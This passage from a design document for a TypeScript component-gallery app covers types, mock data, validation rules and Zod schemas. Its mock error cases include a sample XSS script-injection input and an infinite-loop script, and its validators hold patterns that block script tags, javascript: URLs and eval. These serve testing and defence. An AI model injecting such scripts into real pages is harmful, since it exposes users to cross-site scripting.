    (obj.tags === undefined || Array.isArray(obj.tags)) &&
    (obj.version === undefined || typeof obj.version === 'string') &&
    (obj.category === undefined || typeof obj.category === 'string')
  );
}

/**
 * Type guard to check if category is valid
 */
export function isValidCategory(category: unknown): category is ComponentCategory {
  return typeof category === 'string' && COMPONENT_CATEGORIES.includes(category as ComponentCategory);
}

// ============================================================================
// UTILITY TYPES
// ============================================================================

/**
 * Partial ComponentDefinition for updates
 */
export type PartialComponent = Partial<ComponentDefinition> & Pick<ComponentDefinition, 'id'>;

/**
 * Component without code fields (metadata only)
 */
export type ComponentMetadata = Omit<ComponentDefinition, 'html' | 'css' | 'javascript'>;

/**
 * Required fields only
 */
export type RequiredComponentFields = Required<Pick<ComponentDefinition,
  | 'id'
  | 'name'
  | 'description'
  | 'author'
  | 'html'
  | 'css'
  | 'createdAt'
>>;
```

---

### 3.2 Application State Types

**File**: `src/types/app-state.ts`

```typescript
import { ComponentDefinition, AppError } from './component';

// ============================================================================
// GALLERY STATE
// ============================================================================

export interface GalleryState {
  // === DATA ===
  components: ComponentDefinition[];
  selectedComponentId: string | null;

  // === FILTERS ===
  filters: GalleryFilters;

  // === UI STATE ===
  modalOpen: boolean;
  loading: boolean;
  error: AppError | null;

  // === ACTIONS ===
  setComponents: (components: ComponentDefinition[]) => void;
  setSelectedComponent: (id: string | null) => void;
  setFilters: (filters: Partial<GalleryFilters>) => void;
  setModalOpen: (open: boolean) => void;
  setLoading: (loading: boolean) => void;
  setError: (error: AppError | null) => void;

  // === COMPUTED ===
  getFilteredComponents: () => ComponentDefinition[];
  getSelectedComponent: () => ComponentDefinition | null;
}

export interface GalleryFilters {
  tags: string[];
  search: string;
  category?: string;
}

// ============================================================================
// DETAIL MODAL STATE
// ============================================================================

export interface DetailState {
  isOpen: boolean;
  selectedComponent: ComponentDefinition | null;
  activeTab: 'preview' | 'html' | 'css' | 'javascript';

  setOpen: (open: boolean) => void;
  setSelectedComponent: (component: ComponentDefinition | null) => void;
  setActiveTab: (tab: DetailState['activeTab']) => void;
  toggleOpen: () => void;
}

// ============================================================================
// UI STATE
// ============================================================================

export interface UIState {
  theme: 'light' | 'dark';
  sidebarOpen: boolean;
  toast: Toast | null;

  setTheme: (theme: UIState['theme']) => void;
  toggleSidebar: () => void;
  showToast: (message: string, severity: 'info' | 'success' | 'warning' | 'error') => void;
  hideToast: () => void;
}

export interface Toast {
  id: string;
  message: string;
  severity: 'info' | 'success' | 'warning' | 'error';
  timestamp: number;
}
```

---

### 3.3 Error Types

**File**: `src/types/errors.ts`

```typescript
// ============================================================================
// ERROR SEVERITY
// ============================================================================

export type ErrorSeverity = 
  | 'info'      // Informational, no action required
  | 'warning'   // Warning, user can continue
  | 'error'     // Error, operation failed
  | 'critical'; // Critical, app may be unstable

// ============================================================================
// ERROR CODES (Discriminated Union)
// ============================================================================

export type ErrorCode =
  | 'ERR_COMPONENT_LOAD_FAILED'
  | 'ERR_COMPONENT_RENDER_FAILED'
  | 'ERR_INVALID_COMPONENT_SCHEMA'
  | 'ERR_SANITIZATION_FAILED'
  | 'ERR_MODAL_LOAD_FAILED'
  | 'ERR_SEARCH_TIMEOUT';

export const ERROR_CODES: readonly ErrorCode[] = [
  'ERR_COMPONENT_LOAD_FAILED',
  'ERR_COMPONENT_RENDER_FAILED',
  'ERR_INVALID_COMPONENT_SCHEMA',
  'ERR_SANITIZATION_FAILED',
  'ERR_MODAL_LOAD_FAILED',
  'ERR_SEARCH_TIMEOUT',
] as const;

// ============================================================================
// APP ERROR (Base Interface)
// ============================================================================

export interface AppError {
  code: ErrorCode;
  message: string;
  severity: ErrorSeverity;
  context?: ErrorContext;
  timestamp: string;
}

export interface ErrorContext {
  componentId?: string;
  details?: Record<string, any>;
}

// ============================================================================
// RENDER ERROR (Specialized)
// ============================================================================

export type RenderErrorType = 'html' | 'css' | 'javascript' | 'timeout';

export interface RenderError {
  type: RenderErrorType;
  message: string;
  originalError?: Error;
}

// ============================================================================
// ERROR FACTORY FUNCTIONS
// ============================================================================

export function createAppError(
  code: ErrorCode,
  message: string,
  severity: ErrorSeverity,
  context?: ErrorContext
): AppError {
  return {
    code,
    message,
    severity,
    context,
    timestamp: new Date().toISOString(),
  };
}

export function createRenderError(
  type: RenderErrorType,
  message: string,
  originalError?: Error
): RenderError {
  return {
    type,
    message,
    originalError,
  };
}

// ============================================================================
// ERROR TYPE GUARDS
// ============================================================================

export function isAppError(error: unknown): error is AppError {
  if (typeof error !== 'object' || error === null) {
    return false;
  }

  const obj = error as Record<string, unknown>;
  return (
    typeof obj.code === 'string' &&
    ERROR_CODES.includes(obj.code as ErrorCode) &&
    typeof obj.message === 'string' &&
    typeof obj.severity === 'string' &&
    typeof obj.timestamp === 'string'
  );
}

export function isRenderError(error: unknown): error is RenderError {
  if (typeof error !== 'object' || error === null) {
    return false;
  }

  const obj = error as Record<string, unknown>;
  return (
    typeof obj.type === 'string' &&
    ['html', 'css', 'javascript', 'timeout'].includes(obj.type as string) &&
    typeof obj.message === 'string'
  );
}
```

---

## 4. Mock Data Structure Analysis

### 4.1 Mock Data Requirements

**Objectives**:
1. Provide **100 diverse components** for gallery demo
2. Cover **all complexity levels**: simple, medium, complex
3. Include **error cases** for testing
4. Ensure **realistic data** representative of production

**Complexity Classification**:

| Level | HTML Size | CSS Size | JavaScript | Tags | Description Length |
|-------|-----------|----------|------------|------|-------------------|
| **Simple** | < 500 bytes | < 500 bytes | None | 1-3 | < 100 chars |
| **Medium** | 500-2000 bytes | 500-2000 bytes | Optional | 3-5 | 100-150 chars |
| **Complex** | > 2000 bytes | > 2000 bytes | Required | 5-8 | 150-200 chars |

### 4.2 Mock Component Factory Function

**File**: `src/mocks/component-factory.ts`

```typescript
import { ComponentDefinition, ComponentCategory } from '../types/component';
import { faker } from '@faker-js/faker'; // Optional: for random data

// ============================================================================
// COMPONENT TEMPLATES
// ============================================================================

interface ComponentTemplate {
  name: string;
  description: string;
  category: ComponentCategory;
  html: string;
  css: string;
  javascript?: string;
  tags: string[];
  complexity: 'simple' | 'medium' | 'complex';
}

const SIMPLE_TEMPLATES: ComponentTemplate[] = [
  {
    name: 'Primary Button',
    description: 'Basic button with primary color',
    category: 'button',
    html: '<button class="btn-primary">Click Me</button>',
    css: `.btn-primary {
      background: #3b82f6;
      color: white;
      padding: 10px 20px;
      border: none;
      border-radius: 4px;
      cursor: pointer;
    }`,
    tags: ['button', 'primary'],
    complexity: 'simple',
  },
  {
    name: 'Text Input',
    description: 'Simple text input field',
    category: 'input',
    html: '<input type="text" class="text-input" placeholder="Enter text" />',
    css: `.text-input {
      padding: 8px 12px;
      border: 1px solid #d1d5db;
      border-radius: 4px;
      font-size: 14px;
    }`,
    tags: ['input', 'form'],
    complexity: 'simple',
  },
  // ... 18 more simple templates
];

const MEDIUM_TEMPLATES: ComponentTemplate[] = [
  {
    name: 'Gradient Button with Hover',
    description: 'Button with gradient background and smooth hover animation',
    category: 'button',
    html: `<button class="btn-gradient">
      <span>Click Me</span>
    </button>`,
    css: `.btn-gradient {
      background: linear-gradient(135deg, #667eea 0%, #764ba2 100%);
      border: none;
      padding: 12px 24px;
      color: white;
      border-radius: 4px;
      cursor: pointer;
      font-size: 16px;
      font-weight: 600;
      transition: all 0.3s ease;
    }
    .btn-gradient:hover {
      transform: translateY(-2px);
      box-shadow: 0 4px 12px rgba(0,0,0,0.2);
    }`,
    javascript: `const btn = document.querySelector('.btn-gradient');
    btn.addEventListener('click', () => {
      btn.style.transform = 'scale(0.95)';
      setTimeout(() => {
        btn.style.transform = '';
      }, 100);
    });`,
    tags: ['button', 'gradient', 'interactive', 'animation'],
    complexity: 'medium',
  },
  // ... 29 more medium templates
];

const COMPLEX_TEMPLATES: ComponentTemplate[] = [
  {
    name: 'Animated Todo List',
    description: 'Interactive todo list with add/remove functionality and smooth animations',
    category: 'form',
    html: `<div class="todo-container">
      <div class="todo-header">
        <input type="text" class="todo-input" placeholder="Add new task..." />
        <button class="todo-add">Add</button>
      </div>
      <ul class="todo-list"></ul>
    </div>`,
    css: `.todo-container {
      max-width: 400px;
      padding: 20px;
      background: white;
      border-radius: 8px;
      box-shadow: 0 2px 8px rgba(0,0,0,0.1);
    }
    .todo-header {
      display: flex;
      gap: 10px;
      margin-bottom: 20px;
    }
    .todo-input {
      flex: 1;
      padding: 10px;
      border: 1px solid #d1d5db;
      border-radius: 4px;
    }
    .todo-add {
      padding: 10px 20px;
      background: #3b82f6;
      color: white;
      border: none;
      border-radius: 4px;
      cursor: pointer;
    }
    .todo-list {
      list-style: none;
      padding: 0;
    }
    .todo-item {
      display: flex;
      justify-content: space-between;
      padding: 12px;
      margin-bottom: 8px;
      background: #f9fafb;
      border-radius: 4px;
      animation: slideIn 0.3s ease;
    }
    @keyframes slideIn {
      from {
        opacity: 0;
        transform: translateX(-20px);
      }
      to {
        opacity: 1;
        transform: translateX(0);
      }
    }
    .todo-delete {
      color: #ef4444;
      cursor: pointer;
      border: none;
      background: none;
    }`,
    javascript: `const input = document.querySelector('.todo-input');
    const addBtn = document.querySelector('.todo-add');
    const list = document.querySelector('.todo-list');

    addBtn.addEventListener('click', addTodo);
    input.addEventListener('keypress', (e) => {
      if (e.key === 'Enter') addTodo();
    });

    function addTodo() {
      const text = input.value.trim();
      if (!text) return;

      const li = document.createElement('li');
      li.className = 'todo-item';
      li.innerHTML = \`
        <span>\${text}</span>
        <button class="todo-delete">Delete</button>
      \`;

      li.querySelector('.todo-delete').addEventListener('click', () => {
        li.remove();
      });

      list.appendChild(li);
      input.value = '';
    }`,
    tags: ['form', 'todo', 'interactive', 'animation', 'list', 'input'],
    complexity: 'complex',
  },
  // ... 49 more complex templates
];

// ============================================================================
// FACTORY FUNCTION
// ============================================================================

export function generateMockComponents(count: number = 100): ComponentDefinition[] {
  const components: ComponentDefinition[] = [];
  
  // Distribution: 20 simple, 30 medium, 50 complex
  const simpleCount = Math.floor(count * 0.2);
  const mediumCount = Math.floor(count * 0.3);
  const complexCount = count - simpleCount - mediumCount;

  // Generate simple components
  for (let i = 0; i < simpleCount; i++) {
    const template = SIMPLE_TEMPLATES[i % SIMPLE_TEMPLATES.length];
    components.push(createComponentFromTemplate(template, i));
  }

  // Generate medium components
  for (let i = 0; i < mediumCount; i++) {
    const template = MEDIUM_TEMPLATES[i % MEDIUM_TEMPLATES.length];
    components.push(createComponentFromTemplate(template, simpleCount + i));
  }

  // Generate complex components
  for (let i = 0; i < complexCount; i++) {
    const template = COMPLEX_TEMPLATES[i % COMPLEX_TEMPLATES.length];
    components.push(createComponentFromTemplate(template, simpleCount + mediumCount + i));
  }

  return components;
}

function createComponentFromTemplate(
  template: ComponentTemplate,
  index: number
): ComponentDefinition {
  const baseDate = new Date('2025-01-01T00:00:00Z').getTime();
  const dayOffset = Math.floor(Math.random() * 180); // Random day within 6 months
  const createdAt = new Date(baseDate + dayOffset * 24 * 60 * 60 * 1000).toISOString();

  return {
    id: crypto.randomUUID(),
    name: `${template.name} ${index > 0 ? '#' + (index + 1) : ''}`.trim(),
    description: template.description,
    author: generateRandomAuthor(),
    html: template.html,
    css: template.css,
    javascript: template.javascript,
    tags: template.tags,
    category: template.category,
    createdAt,
    version: '1.0.0',
    license: 'MIT',
  };
}

function generateRandomAuthor(): string {
  const firstNames = ['Alice', 'Bob', 'Carol', 'David', 'Eve', 'Frank', 'Grace', 'Henry'];
  const lastNames = ['Designer', 'Developer', 'Smith', 'Johnson', 'Williams', 'Brown', 'Davis'];
  
  const firstName = firstNames[Math.floor(Math.random() * firstNames.length)];
  const lastName = lastNames[Math.floor(Math.random() * lastNames.length)];
  
  return `${firstName} ${lastName}`;
}

// ============================================================================
// ERROR CASE MOCK COMPONENTS
// ============================================================================

export function generateErrorCaseMockComponents(): ComponentDefinition[] {
  return [
    // Error Case 1: Missing required field (will fail validation)
    {
      id: 'error-001',
      name: 'Invalid Component',
      description: 'Component with missing HTML field',
      author: 'Error Tester',
      html: '', // INVALID: empty HTML
      css: '',
      createdAt: new Date().toISOString(),
    } as ComponentDefinition,

    // Error Case 2: Malformed HTML
    {
      id: 'error-002',
      name: 'Malformed HTML Component',
      description: 'Component with unclosed tags',
      author: 'Error Tester',
      html: '<div><button>Unclosed', // INVALID: unclosed tags
      css: '',
      createdAt: new Date().toISOString(),
    },

    // Error Case 3: Dangerous content (XSS attempt)
    {
      id: 'error-003',
      name: 'XSS Attempt Component',
      description: 'Component with script injection attempt',
      author: 'Attacker',
      html: '<div><script>alert("xss")</script></div>', // INVALID: script tag
      css: '',
      createdAt: new Date().toISOString(),
    },

    // Error Case 4: Invalid JavaScript
    {
      id: 'error-004',
      name: 'Syntax Error JavaScript',
      description: 'Component with invalid JavaScript syntax',
      author: 'Error Tester',
      html: '<button id="btn">Click</button>',
      css: '',
      javascript: 'const x = {;', // INVALID: syntax error
      createdAt: new Date().toISOString(),
    },

    // Error Case 5: Infinite loop JavaScript
    {
      id: 'error-005',
      name: 'Infinite Loop Component',
      description: 'Component that will timeout',
      author: 'Error Tester',
      html: '<div>Test</div>',
      css: '',
      javascript: 'while(true) { /* infinite loop */ }', // Will timeout
      createdAt: new Date().toISOString(),
    },
  ];
}
```

### 4.3 Mock Data Diversity Strategy

**Category Distribution** (100 components):
```typescript
{
  button: 25,        // Buttons, CTAs
  form: 20,          // Inputs, forms, validation
  layout: 15,        // Grids, containers, flexbox
  card: 15,          // Cards, panels
  navigation: 10,    // Navbars, menus, breadcrumbs
  modal: 5,          // Modals, dialogs, popups
  input: 5,          // Specialized inputs (date, range, etc.)
  animation: 3,      // Pure animation components
  other: 2,          // Misc
}
```

**Tag Diversity** (Top 30 tags):
```typescript
const TOP_TAGS = [
  'button', 'gradient', 'interactive', 'animation',
  'form', 'input', 'validation', 'responsive',
  'card', 'layout', 'grid', 'flex',
  'navigation', 'menu', 'modal', 'popup',
  'hover', 'transition', 'shadow', 'border',
  'dark-mode', 'light-theme', 'accessible',
  'mobile-first', 'touch-friendly', 'keyboard-nav',
  'loading', 'spinner', 'progress', 'notification'
];
```

---

## 5. Type Validation Rules Matrix

### 5.1 Validation Rules Overview

| Field | Rule # | Rule Description | Severity | Error Code |
|-------|--------|------------------|----------|------------|
| **id** | V-ID-01 | MUST be non-empty string | CRITICAL | ERR_INVALID_COMPONENT_SCHEMA |
| | V-ID-02 | MUST match UUID v4 format | CRITICAL | ERR_INVALID_COMPONENT_SCHEMA |
| | V-ID-03 | MUST be unique across all components | CRITICAL | ERR_DUPLICATE_COMPONENT_ID |
| **name** | V-NAME-01 | MUST be 1-100 characters (trimmed) | CRITICAL | ERR_INVALID_COMPONENT_SCHEMA |
| | V-NAME-02 | MUST NOT contain HTML/script tags | CRITICAL | ERR_INVALID_COMPONENT_SCHEMA |
| **description** | V-DESC-01 | MUST be 1-200 characters (trimmed) | CRITICAL | ERR_INVALID_COMPONENT_SCHEMA |
| | V-DESC-02 | MUST NOT contain HTML/script tags | CRITICAL | ERR_INVALID_COMPONENT_SCHEMA |
| **author** | V-AUTH-01 | MUST be 1-50 characters (trimmed) | CRITICAL | ERR_INVALID_COMPONENT_SCHEMA |
| | V-AUTH-02 | MUST NOT contain HTML/script tags | CRITICAL | ERR_INVALID_COMPONENT_SCHEMA |
| **html** | V-HTML-01 | MUST be non-empty string | CRITICAL | ERR_INVALID_COMPONENT_SCHEMA |
| | V-HTML-02 | MUST be valid parseable HTML | CRITICAL | ERR_INVALID_COMPONENT_SCHEMA |
| | V-HTML-03 | MUST NOT contain `<script>` tags | CRITICAL | ERR_SANITIZATION_FAILED |
| | V-HTML-04 | MUST NOT contain `<iframe>` tags | CRITICAL | ERR_SANITIZATION_FAILED |
| | V-HTML-05 | MUST NOT contain `on*` event handlers | CRITICAL | ERR_SANITIZATION_FAILED |
| | V-HTML-06 | MUST NOT contain `javascript:` protocol | CRITICAL | ERR_SANITIZATION_FAILED |
| | V-HTML-07 | MUST be < 100KB (configurable) | HIGH | ERR_INVALID_COMPONENT_SCHEMA |
| | V-HTML-08 | MUST pass DOMPurify sanitization | CRITICAL | ERR_SANITIZATION_FAILED |
| **css** | V-CSS-01 | CAN be empty string | INFO | N/A |
| | V-CSS-02 | MUST NOT contain `javascript:` | CRITICAL | ERR_SANITIZATION_FAILED |
| | V-CSS-03 | MUST NOT contain `expression()` | CRITICAL | ERR_SANITIZATION_FAILED |
| | V-CSS-04 | MUST NOT import external URLs | HIGH | ERR_INVALID_COMPONENT_SCHEMA |
| | V-CSS-05 | MUST have balanced braces | HIGH | ERR_INVALID_COMPONENT_SCHEMA |
| | V-CSS-06 | SHOULD be < 50KB | MEDIUM | N/A |
| **createdAt** | V-TIME-01 | MUST be valid ISO 8601 timestamp | CRITICAL | ERR_INVALID_COMPONENT_SCHEMA |
| | V-TIME-02 | MUST be parseable by `new Date()` | CRITICAL | ERR_INVALID_COMPONENT_SCHEMA |
| | V-TIME-03 | SHOULD NOT be in the future | MEDIUM | ERR_INVALID_COMPONENT_SCHEMA |
| **javascript** | V-JS-01 | CAN be undefined | INFO | N/A |
| | V-JS-02 | MUST be valid JavaScript if present | HIGH | ERR_COMPONENT_RENDER_FAILED |
| | V-JS-03 | MUST NOT access `window.parent` | CRITICAL | ERR_COMPONENT_RENDER_FAILED |
| | V-JS-04 | MUST NOT access `localStorage` | CRITICAL | ERR_COMPONENT_RENDER_FAILED |
| | V-JS-05 | MUST NOT use `eval()` | CRITICAL | ERR_COMPONENT_RENDER_FAILED |
| | V-JS-06 | SHOULD be < 50KB | MEDIUM | N/A |
| | V-JS-07 | MUST timeout after 5s | CRITICAL | ERR_COMPONENT_RENDER_FAILED |
| **thumbnail** | V-THUMB-01 | CAN be undefined | INFO | N/A |
| | V-THUMB-02 | MUST be HTTP(S) URL or data URI | HIGH | ERR_INVALID_COMPONENT_SCHEMA |
| | V-THUMB-03 | MUST NOT be `javascript:` protocol | CRITICAL | ERR_SANITIZATION_FAILED |
| | V-THUMB-04 | SHOULD be < 500KB | MEDIUM | N/A |
| **tags** | V-TAGS-01 | CAN be undefined or empty array | INFO | N/A |
| | V-TAGS-02 | MUST be array if present | HIGH | ERR_INVALID_COMPONENT_SCHEMA |
| | V-TAGS-03 | MUST have max 10 tags | MEDIUM | ERR_INVALID_COMPONENT_SCHEMA |
| | V-TAGS-04 | EACH tag MUST be 1-50 characters | HIGH | ERR_INVALID_COMPONENT_SCHEMA |
| | V-TAGS-05 | EACH tag MUST be alphanumeric + `-_` | HIGH | ERR_INVALID_COMPONENT_SCHEMA |
| | V-TAGS-06 | SHOULD be lowercase | LOW | N/A |
| | V-TAGS-07 | MUST NOT have duplicates | MEDIUM | ERR_INVALID_COMPONENT_SCHEMA |

**Total Validation Rules**: 42

### 5.2 Validation Implementation Strategy

**Layered Validation Approach**:

```typescript
// Layer 1: TypeScript static types (compile-time)
const component: ComponentDefinition = { ... };

// Layer 2: Schema validation (runtime)
const validationResult = validateComponentSchema(component);
if (!validationResult.valid) {
  throw new Error(validationResult.errors.join(', '));
}

// Layer 3: Sanitization (before render)
const sanitized = {
  ...component,
  html: sanitizeHTML(component.html),
};

// Layer 4: Runtime guards (during execution)
if (!isComponentDefinition(data)) {
  throw new TypeError('Invalid component data');
}
```

---

## 6. Type Safety Strategies

### 6.1 Static Type Safety (Compile-Time)

**Strategy 1: Strict TypeScript Configuration**

```json
// tsconfig.json
{
  "compilerOptions": {
    "strict": true,
    "strictNullChecks": true,
    "strictFunctionTypes": true,
    "strictBindCallApply": true,
    "strictPropertyInitialization": true,
    "noImplicitAny": true,
    "noImplicitThis": true,
    "noImplicitReturns": true,
    "noFallthroughCasesInSwitch": true,
    "noUnusedLocals": true,
    "noUnusedParameters": true,
    "noUncheckedIndexedAccess": true,
    "exactOptionalPropertyTypes": true
  }
}
```

**Strategy 2: Readonly Types for Immutability**

```typescript
// Make ComponentDefinition readonly
type ReadonlyComponentDefinition = Readonly<ComponentDefinition>;

// Deep readonly for nested objects
type DeepReadonly<T> = {
  readonly [P in keyof T]: T[P] extends object ? DeepReadonly<T[P]> : T[P];
};

type ImmutableComponent = DeepReadonly<ComponentDefinition>;
```

**Strategy 3: Discriminated Unions for Variants**

```typescript
// Error types as discriminated union
type AppError =
  | { code: 'ERR_COMPONENT_LOAD_FAILED'; componentId: string; reason: string }
  | { code: 'ERR_COMPONENT_RENDER_FAILED'; componentId: string; errorType: RenderErrorType }
  | { code: 'ERR_INVALID_COMPONENT_SCHEMA'; missingFields: string[] }
  | { code: 'ERR_SANITIZATION_FAILED'; reason: string }
  | { code: 'ERR_MODAL_LOAD_FAILED'; details: string }
  | { code: 'ERR_SEARCH_TIMEOUT'; partialResults: number };

// Type narrowing works automatically
function handleError(error: AppError) {
  switch (error.code) {
    case 'ERR_COMPONENT_LOAD_FAILED':
      console.log(error.componentId); // TypeScript knows this field exists
      break;
    case 'ERR_INVALID_COMPONENT_SCHEMA':
      console.log(error.missingFields); // Type-safe access
      break;
    // ...
  }
}
```

### 6.2 Runtime Type Safety (Zod Schema)

**File**: `src/validation/component-schema.ts`

```typescript
import { z } from 'zod';
import { ComponentDefinition, ComponentCategory } from '../types/component';

// ============================================================================
// ZOD SCHEMAS
// ============================================================================

const UUID_REGEX = /^[0-9a-f]{8}-[0-9a-f]{4}-4[0-9a-f]{3}-[89ab][0-9a-f]{3}-[0-9a-f]{12}$/i;
const ISO_8601_REGEX = /^\d{4}-\d{2}-\d{2}T\d{2}:\d{2}:\d{2}(\.\d{3})?Z?$/;
const TAG_REGEX = /^[a-z0-9_-]+$/;

export const ComponentDefinitionSchema = z.object({
  // Required fields
  id: z.string()
    .min(1, 'ID cannot be empty')
    .regex(UUID_REGEX, 'ID must be valid UUID v4'),
  
  name: z.string()
    .trim()
    .min(1, 'Name must be at least 1 character')
    .max(100, 'Name must be at most 100 characters')
    .refine(
      (val) => !/<script|<iframe|javascript:/i.test(val),
      'Name cannot contain HTML/script tags'
    ),
  
  description: z.string()
    .trim()
    .min(1, 'Description must be at least 1 character')
    .max(200, 'Description must be at most 200 characters')
    .refine(
      (val) => !/<script|<iframe|javascript:/i.test(val),
      'Description cannot contain HTML/script tags'
    ),
  
  author: z.string()
    .trim()
    .min(1, 'Author cannot be empty')
    .max(50, 'Author must be at most 50 characters'),
  
  html: z.string()
    .min(1, 'HTML cannot be empty')
    .max(100000, 'HTML exceeds 100KB limit')
    .refine(
      (val) => !/<script|<iframe/i.test(val),
      'HTML cannot contain <script> or <iframe> tags'
    ),
  
  css: z.string()
    .max(50000, 'CSS exceeds 50KB limit')
    .refine(
      (val) => !/javascript:|expression\(/i.test(val),
      'CSS cannot contain javascript: or expression()'
    ),
  
  createdAt: z.string()
    .regex(ISO_8601_REGEX, 'createdAt must be ISO 8601 format')
    .refine(
      (val) => !isNaN(new Date(val).getTime()),
      'createdAt must be valid date'
    )
    .refine(
      (val) => new Date(val).getTime() <= Date.now(),
      'createdAt cannot be in the future'
    ),

  // Optional fields
  javascript: z.string()
    .max(50000, 'JavaScript exceeds 50KB limit')
    .optional(),
  
  thumbnail: z.string()
    .refine(
      (val) => {
        if (!val) return true;
        return val.startsWith('data:image/') || /^https?:\/\//i.test(val);
      },
      'Thumbnail must be HTTP(S) URL or data URI'
    )
    .optional(),
  
  tags: z.array(
    z.string()
      .min(1)
      .max(50)
      .regex(TAG_REGEX, 'Tag must contain only alphanumeric, hyphen, or underscore')
  )
    .max(10, 'Maximum 10 tags allowed')
    .optional(),
  
  version: z.string()
    .regex(/^\d+\.\d+\.\d+$/, 'Version must be semver format (e.g., 1.0.0)')
    .optional(),
  
  category: z.enum([
    'button', 'form', 'layout', 'card', 'navigation',
    'modal', 'input', 'animation', 'other'
  ]).optional(),
  
  license: z.string().optional(),
  dependencies: z.array(z.string()).optional(),
  metadata: z.record(z.any()).optional(),
});

// ============================================================================
// VALIDATION FUNCTIONS
// ============================================================================

export function validateComponentDefinition(
  data: unknown
): { success: true; data: ComponentDefinition } | { success: false; errors: string[] } {
  const result = ComponentDefinitionSchema.safeParse(data);
  
  if (result.success) {
    return { success: true, data: result.data as ComponentDefinition };
  } else {
    const errors = result.error.errors.map(err => `${err.path.join('.')}: ${err.message}`);
    return { success: false, errors };
  }
}

export function assertComponentDefinition(data: unknown): asserts data is ComponentDefinition {
  const result = ComponentDefinitionSchema.safeParse(data);
  if (!result.success) {
    throw new Error(`Invalid ComponentDefinition: ${result.error.message}`);
  }
}
```

### 6.3 Type Guard Functions

**File**: `src/utils/type-guards.ts`

```typescript
import { ComponentDefinition, GalleryItem, AppError, ComponentCategory } from '../types';

// ============================================================================
// BASIC TYPE GUARDS
// ============================================================================

export function isString(value: unknown): value is string {
  return typeof value === 'string';
}

export function isNumber(value: unknown): value is number {
  return typeof value === 'number' && !isNaN(value);
}

export function isObject(value: unknown): value is Record<string, unknown> {
  return typeof value === 'object' && value !== null && !Array.isArray(value);
}

export function isArray<T>(value: unknown, itemGuard?: (item: unknown) => item is T): value is T[] {
  if (!Array.isArray(value)) return false;
  if (!itemGuard) return true;
  return value.every(itemGuard);
}

// ============================================================================
// COMPONENT TYPE GUARDS
// ============================================================================

export function isComponentDefinition(data: unknown): data is ComponentDefinition {
  if (!isObject(data)) return false;

  // Check required fields
  return (
    isString(data.id) &&
    isString(data.name) &&
    isString(data.description) &&
    isString(data.author) &&
    isString(data.html) &&
    isString(data.css) &&
    isString(data.createdAt) &&
    // Optional fields
    (data.javascript === undefined || isString(data.javascript)) &&
    (data.thumbnail === undefined || isString(data.thumbnail)) &&
    (data.tags === undefined || isArray(data.tags, isString)) &&
    (data.version === undefined || isString(data.version)) &&
    (data.category === undefined || isString(data.category))
  );
}

export function isGalleryItem(data: unknown): data is GalleryItem {
  if (!isObject(data)) return false;

  return (
    isString(data.id) &&
    isString(data.name) &&
    isString(data.description) &&
    isString(data.author) &&
    (data.thumbnail === undefined || isString(data.thumbnail)) &&
    (data.tags === undefined || isArray(data.tags, isString)) &&
    (data.category === undefined || isString(data.category))
  );
}

// ============================================================================
// ERROR TYPE GUARDS
// ============================================================================

const ERROR_CODES = [
  'ERR_COMPONENT_LOAD_FAILED',
  'ERR_COMPONENT_RENDER_FAILED',
  'ERR_INVALID_COMPONENT_SCHEMA',
  'ERR_SANITIZATION_FAILED',
  'ERR_MODAL_LOAD_FAILED',
  'ERR_SEARCH_TIMEOUT',
] as const;

export function isAppError(value: unknown): value is AppError {
  if (!isObject(value)) return false;

  return (
    isString(value.code) &&
    ERROR_CODES.includes(value.code as any) &&
    isString(value.message) &&
    isString(value.severity) &&
    ['info', 'warning', 'error', 'critical'].includes(value.severity as string) &&
    isString(value.timestamp)
  );
}

// ============================================================================
// CATEGORY TYPE GUARD
// ============================================================================

const VALID_CATEGORIES: readonly ComponentCategory[] = [
  'button', 'form', 'layout', 'card', 'navigation',
  'modal', 'input', 'animation', 'other'
];

export function isValidCategory(value: unknown): value is ComponentCategory {
  return isString(value) && VALID_CATEGORIES.includes(value as ComponentCategory);
}
```

---

## 7. Runtime Type Guards Design

### 7.1 Type Guard Pattern

**Pattern**: Predicate function that narrows types

```typescript
function isType(value: unknown): value is TargetType {
  // Runtime checks
  return /* boolean expression */;
}
```

**Usage**:
```typescript
function processData(data: unknown) {
  if (isComponentDefinition(data)) {
    // TypeScript now knows: data is ComponentDefinition
    console.log(data.html); // Type-safe access
  } else {
    throw new Error('Invalid component data');
  }
}
```

### 7.2 Advanced Type Guards

**Generic Array Type Guard**:
```typescript
function isArrayOf<T>(
  value: unknown,
  itemGuard: (item: unknown) => item is T
): value is T[] {
  return Array.isArray(value) && value.every(itemGuard);
}

// Usage
if (isArrayOf(data, isComponentDefinition)) {
  // data is ComponentDefinition[]
  data.forEach(comp => console.log(comp.name));
}
```

**Nullable Type Guard**:
```typescript
function isNullable<T>(
  value: unknown,
  guard: (val: unknown) => val is T
): value is T | null {
  return value === null || guard(value);
}

// Usage
if (isNullable(data, isString)) {
  // data is string | null
  const upper = data?.toUpperCase();
}
```

**Union Type Guard**:
```typescript
function isOneOf<T extends readonly string[]>(
  value: unknown,
  allowedValues: T
): value is T[number] {
  return typeof value === 'string' && allowedValues.includes(value as any);
}

// Usage
const SEVERITIES = ['info', 'warning', 'error', 'critical'] as const;
if (isOneOf(data, SEVERITIES)) {
  // data is 'info' | 'warning' | 'error' | 'critical'
}
```

### 7.3 Assertion Functions

**Assertion Pattern**: Throw if invalid

```typescript
function assertComponentDefinition(data: unknown): asserts data is ComponentDefinition {
  if (!isComponentDefinition(data)) {
    throw new TypeError('Data is not a valid ComponentDefinition');
  }
}

// Usage
function processComponent(data: unknown) {
  assertComponentDefinition(data);
  // TypeScript now knows: data is ComponentDefinition
  console.log(data.html); // No error
}
```

**Generic Assertion**:
```typescript
function assert<T>(
  value: unknown,
  guard: (val: unknown) => val is T,
  message: string
): asserts value is T {
  if (!guard(value)) {
    throw new TypeError(message);
  }
}

// Usage
assert(data, isComponentDefinition, 'Invalid component');
// data is now ComponentDefinition
```

---

## 8. TypeScript Advanced Patterns

### 8.1 Utility Types Usage

**Pick - Extract Subset**:
```typescript
// GalleryItem is a subset of ComponentDefinition
type GalleryItem = Pick<ComponentDefinition, 
  'id' | 'name' | 'description' | 'author' | 'thumbnail' | 'tags' | 'category'
>;
```

**Omit - Exclude Fields**:
```typescript
// Component without code fields
type ComponentMetadata = Omit<ComponentDefinition, 'html' | 'css' | 'javascript'>;
```

**Partial - Make Optional**:
```typescript
// For update operations
type PartialComponent = Partial<ComponentDefinition> & Pick<ComponentDefinition, 'id'>;

function updateComponent(updates: PartialComponent) {
  // Only id is required, all other fields optional
}
```

**Required - Make Required**:
```typescript
// Ensure all optional fields are present
type CompleteComponent = Required<ComponentDefinition>;
```

**Readonly - Immutable**:
```typescript
